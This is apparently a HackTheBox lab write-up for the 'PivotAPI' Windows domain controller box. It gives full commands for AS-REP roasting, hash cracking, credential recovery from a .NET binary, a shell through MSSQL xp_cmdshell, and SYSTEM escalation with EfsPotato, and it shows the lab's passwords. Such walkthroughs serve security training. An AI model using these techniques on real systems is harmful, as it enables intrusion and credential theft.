---
title: "HackTheBox: PivotAPI"
date: 2026-12-23
categories: [HackTheBox]
tags: [Windows, Active Directory, Networking, Reverse Engineering, Privilege Escalation]
published: true
difficulty: Insane
---

This box is rated insane difficulty on HTB. It involves us extracting file metadata from an FTP server allowing anonymous logins to AS-REP roast a user and crack their hash. We then reverse engineer a .NET binary that holds hardcoded credentials for an MSSQL server and grab a shell using `sa` privileges. Finally, we can abuse `SeImpersonatePrivilege` while bypassing firewall rules to execute commands as SYSTEM.

## Host Scanning
I begin with an Nmap scan against the target IP; Repeating the same for UDP only yields the typical AD ports.

```
└─$ sudo nmap -p- -sCV --min-rate 2500 10.129.228.115 -oN fullscan-tcp
Starting Nmap 7.98 ( https://nmap.org ) at 2026-12-23 03:42 +0000
Nmap scan report for 10.129.228.115
Host is up (0.075s latency).
Not shown: 65516 filtered tcp ports (no-response)
PORT      STATE SERVICE       VERSION
21/tcp    open  ftp           Microsoft ftpd
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| 02-19-21  02:06PM               103106 10.1.1.414.6453.pdf
| 02-19-21  02:06PM               656029 28475-linux-stack-based-buffer-overflows.pdf
| 02-19-21  11:55AM              1802642 BHUSA09-McDonald-WindowsHeap-PAPER.pdf
| 02-19-21  02:06PM              1018160 ExploitingSoftware-Ch07.pdf
| 08-08-20  12:18PM               219091 notes1.pdf
| 08-08-20  12:34PM               279445 notes2.pdf
| 08-08-20  12:41PM                  105 README.txt
|_02-19-21  02:06PM              1301120 RHUL-MA-2009-06.pdf
| ftp-syst: 
|_  SYST: Windows_NT
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-23 03:43:54Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: LicorDeBellota.htb, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
1433/tcp  open  ms-sql-s      Microsoft SQL Server 2019 15.00.2000.00; RTM
|_ssl-date: 2026-12-23T03:45:22+00:00; +1s from scanner time.
| ms-sql-info: 
|   10.129.228.115:1433: 
|     Version: 
|       name: Microsoft SQL Server 2019 RTM
|       number: 15.00.2000.00
|       Product: Microsoft SQL Server 2019
|       Service pack level: RTM
|       Post-SP patches applied: false
|_    TCP port: 1433
| ssl-cert: Subject: commonName=SSL_Self_Signed_Fallback
| Not valid before: 2026-12-23T03:40:43
|_Not valid after:  2056-12-23T03:40:43
| ms-sql-ntlm-info: 
|   10.129.228.115:1433: 
|     Target_Name: LICORDEBELLOTA
|     NetBIOS_Domain_Name: LICORDEBELLOTA
|     NetBIOS_Computer_Name: PIVOTAPI
|     DNS_Domain_Name: LicorDeBellota.htb
|     DNS_Computer_Name: PivotAPI.LicorDeBellota.htb
|     DNS_Tree_Name: LicorDeBellota.htb
|_    Product_Version: 10.0.17763
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: LicorDeBellota.htb, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
9389/tcp  open  mc-nmf        .NET Message Framing
49669/tcp open  msrpc         Microsoft Windows RPC
49677/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49678/tcp open  msrpc         Microsoft Windows RPC
49695/tcp open  msrpc         Microsoft Windows RPC
49708/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: PIVOTAPI; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-12-23T03:44:44
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 178.16 seconds
```

Looks like a Windows machine with Active Directory components installed on it, more specifically a Domain Controller.

## Service Enumeration
There are no web servers present, however the standout ports are FTP on 21 and MSSQL on 1433. LDAP is leaking the Fully Qualified Domain Name of `PivotAPI.LicorDeBellota.htb`, which I add to my `/etc/hosts` file. This is not an assumed breach scenario, so I'll check SMB, LDAP, and RPC to see if Guest/Null authentication is allowed on any.

```
└─$ nxc smb PivotAPI.LicorDeBellota.htb -u 'Guest' -p '' --shares

└─$ rpcclient PivotAPI.LicorDeBellota.htb -U ''%''

└─$ ldapsearch -x -H ldap://PivotAPI.LicorDeBellota.htb -b "dc=licordebellota,dc=htb" "(objectClass=*)"
```

![](/assets/img/2026-12-23-PivotAPI/1.png)

Denied on all counts, but looking back at the scan, we can also see that FTP allows for anonymous logins and holds some PDFs to check out.

```
└─$ ftp PivotAPI.LicorDeBellota.htb

ftp> binary

ftp> prompt

ftp> mget *
```

## Initial Access
After downloading all the documents from the share (making sure to swap the mode to binary so nothing get's corrupted), we find that they all cover topics like heap/stack exploitation and overflow vulnerabilities.

### File Metadata
Most of these were great research papers, but didn't give us anything useful for attacking this DC. That was until I checked the metadata of each PDF and found that the Author/Creator didn't match the name on the paper.

```
└─$ exiftool *.pdf
```

![](/assets/img/2026-12-23-PivotAPI/2.png)

### AS-REP Roasting
This may mean that `alex` is a domain user, and since Kerberos is exposed, we can attempt to AS-REP roast or brute force their password entirely. I add that name plus a few others in the metadata output and then use Impacket's [GetNPUsers.py](https://github.com/fortra/impacket/blob/master/examples/GetNPUsers.py) script to see if any accounts have pre-authentication disabled.

```
└─$ impacket-GetNPUsers -usersfile users.txt -no-pass -dc-ip 10.129.228.115 LicorDeBellota.htb/
```

![](/assets/img/2026-12-23-PivotAPI/3.png)

Sure enough, we get a hash back for the `kaorz` user's account. Sending that over to Hashcat or JohnTheRipper gives us the plaintext password and we can start enumerating the domain with those credentials.

```
└─$ hashcat -m 18200 hash /opt/seclists/rockyou.txt
```

![](/assets/img/2026-12-23-PivotAPI/4.png)

### Converting .msg files
Looking through the SMB shares we have access to reveals a HelpDesk folder within the Netlogon one. This holds an executable that presumably restart the Oracle service, plus two Microsoft Outlook messages (`.msg` extensions).

![](/assets/img/2026-12-23-PivotAPI/5.png)

It's a bit funky to convert `.msg` files on Linux but we can use a perl tool called [email-outlook-message-perl](https://github.com/mvz/email-outlook-message-perl) to output them into a readable format.

```
└─$ git clone https://github.com/mvz/email-outlook-message-perl

└─$ cd email-outlook-message-perl/script

└─$ perl -I../lib ./msgconvert "../../WinRM Service.msg"

└─$ perl -I../lib ./msgconvert "../../Server MSSQL.msg"
```

> You might need to install dependencies if these commands fail to work

With them converted, we can see a message from the HelpDesk team speaking of problems with the Oracle database and how they've decided to migrate to Microsoft SQL Server. Crucially, they've created a binary that automatically logs into the Oracle service and restart it, meaning that there are hardcoded credentials inside.

![](/assets/img/2026-12-23-PivotAPI/6.png)

The other message reveals that WinRM is not exposed externally due to security reasons. They've also blocked TCP, UDP, and ICMP output in an attempt to block any attempts at attackers grabbing a shell.

![](/assets/img/2026-12-23-PivotAPI/7.png)

> A fun fact is that one of the creators of this box actually created the Evil-WinRM tool and it seems like they thought it's almost too easy once you have credentials for a user in the Remote Management group. This made the box feel way more realistic and forced an alternate route to dropping a shell later on.

### Reverse Engineering .NET Binary
So the next step is to reverse engineer the executable and recover the hardcoded credentials, which are most likely reused for MSSQL. I'll fire up Ghidra and get to searching.

```
└─$ ghidra
```

From past experience, I know that the program will most likely call the a function like `CreateProcessWithLogonW` or `CreateProcessWithTokenW` in order to establish a security context as the specified user (which is probably a service account here). 

![](/assets/img/2026-12-23-PivotAPI/8.png)

Ghidra doesn't show any imports matching anything of the sort and a quick look around shows that it's pretty obfuscated, so I won't waste any more time reversing statically.

Swapping to my Windows VM and analyzing what the program does dynamically using [ProcMon](https://learn.microsoft.com/en-us/sysinternals/downloads/procmon) shows a few operations pointing to a batch file in our local user's temp directory.

![](/assets/img/2026-12-23-PivotAPI/9.png)

Going to check out that batch file's contents fails due to it being deleted after the fact. In order to find out what's in it, I'll run a continuous PowerShell loop that copies that batch file into my working directory.

```
PS> while($true) { ls -Path ~\AppData\Local\Temp\*.tmp -recurse -filter *.bat | ForEach-Object { copy $_.fullname .\$_name ; echo $_.name }}
```

After running the binary in another terminal we have the batch file in tact. Taking a look at it shows that it performs a username check and once that passes, echoes Base64 encoded content into a `.txt` file.

![](/assets/img/2026-12-23-PivotAPI/10.png)

Presuming that `.txt` file holds sensitive info, we need to satisfy the username check and run it locally to recover what's inside. This can easily be done by just removing those lines. 

We'll also need to do this at the end of the batch script to the lines that delete the decoding PowerShell script, the `oracle.txt` file, and the executable itself.

![](/assets/img/2026-12-23-PivotAPI/11.png)

Once we run the script, we now have a the new files in the `C:\ProgramData\` directory.

![](/assets/img/2026-12-23-PivotAPI/12.png)

This binary is similar to the previous one, in it being obfuscated and not easy enough to reverse statically for it to be worth doing. I'll swap to using a tool like [API Monitor](http://www.rohitab.com/apimonitor) and look for anything that stands out regarding authentication. You can also use [dnSpy](https://github.com/dnspy/dnspy), I'm just more familiar with the former.

![](/assets/img/2026-12-23-PivotAPI/13.png)

Running the binary with a filter on interesting API calls reveals the exact line I've been hunting for. 

```
CreateProcessWithLogonW ( "svc_oracle", "", "#oracle_s3rV1c3!2010", 0, NULL, ""c:\windows\system32\cmd.exe" /c sc.exe stop OracleServiceXE; sc.exe start OracleServiceXE", 0, NULL, "C:\ProgramData", 0x000000000234e120, 0x0000000003f61c68 )  FALSE   1326 = The user name or password is incorrect.
```

It creates a logon for the `svc_oracle` user with its credentials and then restarts OracleServiceXE through a cmd shell. The `lpUsername` and `lpPassword` parameters are what we want from this. With these credentials in hand, I'll enumerate what further access they grant us. 

Attempting to use these outright fails, but thinking back to the Outlook messages, we know they've migrated to MSSQL. This likely means they've updated the password but may have kept that same template. 

### Shell via MSSQL
Using Impacket's [mssqlclient.py](https://github.com/fortra/impacket/blob/master/examples/mssqlclient.py) script, I guess a few variations and get a valid login after changing `oracle` to `mssql` and `2010` to `2020` (the year the service was migrated). I also target the `sa` user who is the default admin for MSSQL servers.

```
└─$ impacket-mssqlclient -dc-ip 10.129.228.115 'LicorDeBellota.htb/sa:#mssql_s3rV1c3!2020@PivotAPI.LicorDeBellota.htb'
```

![](/assets/img/2026-12-23-PivotAPI/14.png)

With sa privileges on the MSSQL server, we can easily grab a shell through the `xp_cmdshell` extended feature which enables command execution. I'll use [mssql_shell.py](https://github.com/Alamot/code-snippets/blob/master/mssql/mssql_shell.py) to automate this (in order for this to work, only put `sa` for the username).

```
└─$ python3 mssql_shell.py
```

![](/assets/img/2026-12-23-PivotAPI/15.png)

## Privilege Escalation
Looking at these token privileges, we have a few ways to SYSTEM already. `SeManageVolumePrivilege` can be abused to backup sensitive files like NTDS.dit in order to dump domain hashes.

### EfsPotato to SYSTEM
A slightly easier way is to abuse `SeImpersonatePrivilege` through one of the newer Potatoes. Since the tight firewalls block outbound TCP, UDP, and ICMP traffic, we need an exploit that performs some type of local coercion against SYSTEM for this to work.

Quickly querying the spooler service shows that it has been disabled (actually in an attempt to prevent this unintended route), so 

```
CMD> sc.exe query spooler
```

![](/assets/img/2026-12-23-PivotAPI/16.png)

I'll use [EfsPotato](https://github.com/zcgonvh/EfsPotato/blob/master/EfsPotato.cs) instead, which uses the MS-EFS RCP API to coerce the machine account into giving up its hash. I compile it on my Windows VM using `csc.exe` and transfer it over to my attacking machine in order to upload it using the built-in feature.

```
PS> C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe efspotato.cs

CMD> UPLOAD efspotato.exe
```

![](/assets/img/2026-12-23-PivotAPI/17.png)

The version of mssql_shell.py I'm using throws an error when uploading since the base64 module's `encodestring` attribute was missing. This is because it's an older script and `encodestring` has been deprecated since Python 3.1; To get it working we can alter the script by replacing `base64.encodestring` with `base64.encodebytes`. 

After doing so, we can upload the binary and execute commands as SYSTEM.

```
CMD> UPLOAD efspotato.exe

CMD> .\efspotato.exe whoami
```

![](/assets/img/2026-12-23-PivotAPI/18.png)

At this point we have full control over the machine and can read the root/user flags to complete this challenge. I stop short of getting an interactive SYSTEM shell due to being short on time but poking a hole in the firewall is easy enough to get one here.

```
CMD> .\efspotato "cmd /c copy C:\users\cybervaca\desktop\root.txt C:\programdata\flag.txt"

CMD> .\efspotato.exe "cmd /c copy C:\Users\3v4Si0N\Desktop\user.txt C:\programdata\flag2.txt"
```

That's all y'all, this box was pretty difficult for me because of the .NET reverse engineering but falls on the easier side of insane boxes. It does require intimate some knowledge of Windows internals and a few tricks to get around defenses, but was still a great learning experience. I hope this was helpful to anyone following along or stuck and happy hacking!
